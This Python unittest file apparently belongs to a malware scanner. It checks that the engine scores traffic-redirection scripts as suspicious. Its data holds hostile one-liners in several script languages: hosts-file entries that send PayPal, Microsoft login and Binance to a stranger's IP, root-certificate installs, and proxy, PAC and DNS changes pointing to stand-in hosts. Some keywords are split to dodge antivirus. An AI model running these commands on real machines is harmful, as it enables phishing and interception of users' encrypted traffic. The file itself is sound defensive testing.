# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts that send the internet traffic of a PC elsewhere. Short lines with made-up addresses that are only rated, never run; '~~' splits
telling words so that no antivirus takes this file for what it describes."""
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')
SITE = 'sends a payment or sign-in site to a computer of a stranger'
READS = 'makes encrypted connections readable for others (own root certificate, rerouted traffic)'
IS = 'Software\\Micro~~soft\\Windows\\Current~~Version\\Internet Set~~tings'
HOSTS = 'System32\\drivers\\etc\\ho~~sts'


def lines(ip, name):
    x = ip + ' ' + name
    return {'bat': 'echo %s>>%%WINDIR%%\\%s' % (x, HOSTS), 'ps1': 'Add-Content "$env:windir\\%s" "%s"' % (HOSTS, x), 'py': 'with open(r"C:\\Windows\\%s","a") as f:\n    f.write("%s")' % (HOSTS, x),
            'js': 'require("fs").appendFileSync("C:\\\\Windows\\\\%s","%s")' % (HOSTS.replace('\\', '\\\\'), x), 'vbs': 'f.OpenTextFile("C:\\Windows\\%s",8).WriteLine "%s"' % (HOSTS, x)}


CERT = {'bat': 'cert~~util -f -addstore root a.cer\n', 'ps1': 'Import-Cert~~ificate -FilePath a.cer -CertStoreLocation Cert:\\LocalMachine\\Root\n'}
ROUTE = {'pac': ('bat', 'reg add "HKCU\\%s" /v AutoConfig~~URL /d "http://p.example.invalid/a.pac" /f' % IS), 'proxy': ('ps1', 'Set-Item~~Property "HKCU:\\%s" Proxy~~Server "p.example.invalid:8080"' % IS),
         'dns': ('bat', 'netsh interface ip set dns "Ethernet" static 203.0.113.7'), 'dns ps1': ('ps1', 'Set-Dns~~ClientServerAddress -InterfaceAlias * -ServerAddresses 203.0.113.7')}


def reasons(ext, text):
    r = E.new_result('')
    E.analyze_blob(r, 'x.' + ext, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return {x[1]: x[0] for x in r['reasons']}


class Rerouted(unittest.TestCase):
    def test_a_payment_site_in_the_hosts_file(self):
        for name in ('www.paypal.com', 'login.microsoftonline.com', 'binance.com'):
            for ext, text in lines('8.8.4.4', name).items():
                with self.subTest(name, ext=ext):
                    self.assertEqual(reasons(ext, text).get(SITE), 45)

    def test_ordinary_hosts_entries(self):
        for ip, name in (('192.168.1.5', 'www.paypal.com'), ('127.0.0.1', 'www.paypal.com'), ('8.8.4.4', 'shop.example.org'), ('8.8.4.4', 'github.com'), ('8.8.4.4', 'paypal.com.example.org')):
            for ext, text in lines(ip, name).items():
                with self.subTest(name, ip=ip, ext=ext):
                    self.assertNotIn(SITE, reasons(ext, text))

    def test_own_certificate_and_rerouted_traffic(self):
        for k, (ext, text) in ROUTE.items():
            with self.subTest(k):
                self.assertEqual(reasons(ext, CERT[ext] + text).get(READS), 25)
                self.assertNotIn(READS, reasons(ext, text))
                self.assertNotIn(READS, reasons(ext, CERT[ext]))

    def test_a_proxy_on_the_own_pc(self):
        """Tools of programmers watch their own traffic like this."""
        for ext, text in ROUTE.values():
            if 'example.invalid' in text:
                self.assertNotIn(READS, reasons(ext, CERT[ext] + text.replace('p.example.invalid', '127.0.0.1')))


if __name__ == '__main__':
    unittest.main()
